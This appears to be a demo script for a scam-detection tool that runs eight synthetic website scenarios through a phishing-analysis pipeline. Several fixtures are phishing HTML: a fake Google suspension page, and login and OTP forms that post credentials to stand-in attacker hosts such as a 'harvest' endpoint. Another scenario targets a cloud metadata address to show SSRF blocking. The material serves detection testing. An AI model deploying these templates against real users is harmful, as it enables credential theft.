"""
Turnkey Local Mentor Demonstration Script (Phase 17).
Executes all 8 synthetic demonstration scenarios through the Website Intelligence
pipeline and prints extracted forms, sensitive fields, destinations, verdicts,
and plain-language explanations.
"""

import os
import sys
import httpx

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT_DIR not in sys.path:
    sys.path.insert(0, ROOT_DIR)

from website_intelligence.dynamic_inspector import DynamicInspectionResult
from website_intelligence.evidence_engine import inspect_html_snapshot, inspect_website_static
from website_intelligence.fetcher import SafeWebsiteFetcher


def _public_dns(host: str, port: int):
    return ["93.184.216.34"]


def main() -> int:
    scenarios = [
        (
            "1. Legitimate Newsletter Form",
            "https://techdigest.example.org/",
            """<html><head><title>Weekly Tech Digest</title></head><body>
               <h1>Subscribe</h1><form action="/subscribe" method="post">
               <label for="em">Email</label><input id="em" type="email" name="email" required />
               <button type="submit">Subscribe</button></form></body></html>""",
        ),
        (
            "2. Legitimate Login Form",
            "https://acme.example.com/login",
            """<html><head><title>Acme Portal Sign In</title></head><body>
               <h1>Sign In</h1><form action="/auth/login" method="post">
               <label for="u">Email</label><input id="u" type="email" name="email" />
               <label for="p">Password</label><input id="p" type="password" name="password" />
               <button type="submit">Sign In</button></form></body></html>""",
        ),
        (
            "3. Synthetic Phishing Login Page (Brand Impersonation)",
            "https://security-notice.example.com/google",
            """<html><head><title>Google Account Security Alert</title></head><body>
               <h1>Google Account Suspended</h1>
               <p>Your account will be deactivated within 24 hours.</p>
               <form action="/verify" method="post">
               <input type="email" name="email" placeholder="Gmail Address" />
               <input type="password" name="password" placeholder="Password" />
               </form></body></html>""",
        ),
        (
            "4. Password & OTP Harvesting Form",
            "https://kyc-alert.example.org/verify",
            """<html><head><title>Urgent Account Verification</title></head><body>
               <p>Verify immediately to avoid suspension.</p>
               <form action="https://collector.evil-domain.xyz/harvest" method="post">
               <input type="password" name="password" placeholder="Password" />
               <input type="text" name="otp" placeholder="Enter 6-digit SMS OTP" />
               </form></body></html>""",
        ),
        (
            "5. Suspicious External Form Destination",
            "https://portal.example.com/signin",
            """<html><head><title>Sign In</title></head><body>
               <form action="https://g00gle-verify.xyz/submit" method="post">
               <input type="email" name="email" />
               <input type="password" name="password" />
               </form></body></html>""",
        ),
        (
            "6. Embedded Google Form (Cross-Origin Iframe)",
            "https://meetup.example.org/rsvp",
            """<html><head><title>Event RSVP</title></head><body>
               <iframe src="https://docs.google.com/forms/d/e/1FAIpQL/viewform" title="RSVP Form"></iframe>
               </body></html>""",
        ),
    ]

    print("=" * 72)
    print("SCAMSHIELD WEBSITE INTELLIGENCE — LOCAL MENTOR DEMO")
    print("=" * 72)

    for title, url, html in scenarios:
        rep = inspect_html_snapshot(submitted_url=url, final_url=url, html=html)
        _print_report(title, rep)

    # 7. JavaScript-Generated Form (SPA Static -> Dynamic)
    spa_html = "<html><body><div id='root'></div><script src='/app.js'></script></body></html>"
    hydrated_html = """
    <html><head><title>Dynamic Login</title></head><body><div id="root">
      <form action="https://steal-creds.xyz/api" method="post">
        <input type="email" name="email" placeholder="Email" />
        <input type="password" name="password" placeholder="Password" />
      </form>
    </div></body></html>"""
    fetcher = SafeWebsiteFetcher(
        dns_resolver=_public_dns,
        transport=httpx.MockTransport(lambda req: httpx.Response(200, headers={"Content-Type": "text/html"}, text=spa_html)),
    )
    rep_dyn = inspect_website_static(
        "https://spa.example.com/",
        fetcher=fetcher,
        include_dynamic=True,
        dynamic_runner=lambda u: DynamicInspectionResult(
            attempted=True,
            dynamic_content_inspected=True,
            rendered_html=hydrated_html,
            final_url=u,
            status_reason="Dynamic DOM rendered in isolated browser context.",
        ),
    )
    _print_report("7. JavaScript-Generated Form (Dynamic Hydration)", rep_dyn)

    # 8. Blocked / Incomplete Inspection (SSRF target)
    rep_blocked = inspect_website_static("http://169.254.169.254/latest/meta-data/")
    _print_report("8. Page That Cannot Be Fully Inspected (SSRF Blocked)", rep_blocked)

    print("\nAll 8 mentor demo scenarios completed successfully.")
    return 0


def _print_report(label: str, rep) -> None:
    print(f"\n--- {label} ---")
    print(f"URL: {rep.website.submitted_url}")
    print(f"Verdict: {rep.risk.verdict} (Score: {rep.risk.score})")
    print(f"Completeness: {rep.inspection.inspection_completeness.value}")
    print(f"What it asks: {rep.plain_language_summary.what_website_asks}")
    print(f"Where sent:   {rep.plain_language_summary.where_info_sent}")
    print(f"Why:          {rep.plain_language_summary.why_suspicious_or_not}")
    print(f"Limitations:  {rep.plain_language_summary.what_could_not_be_verified}")


if __name__ == "__main__":
    raise SystemExit(main())
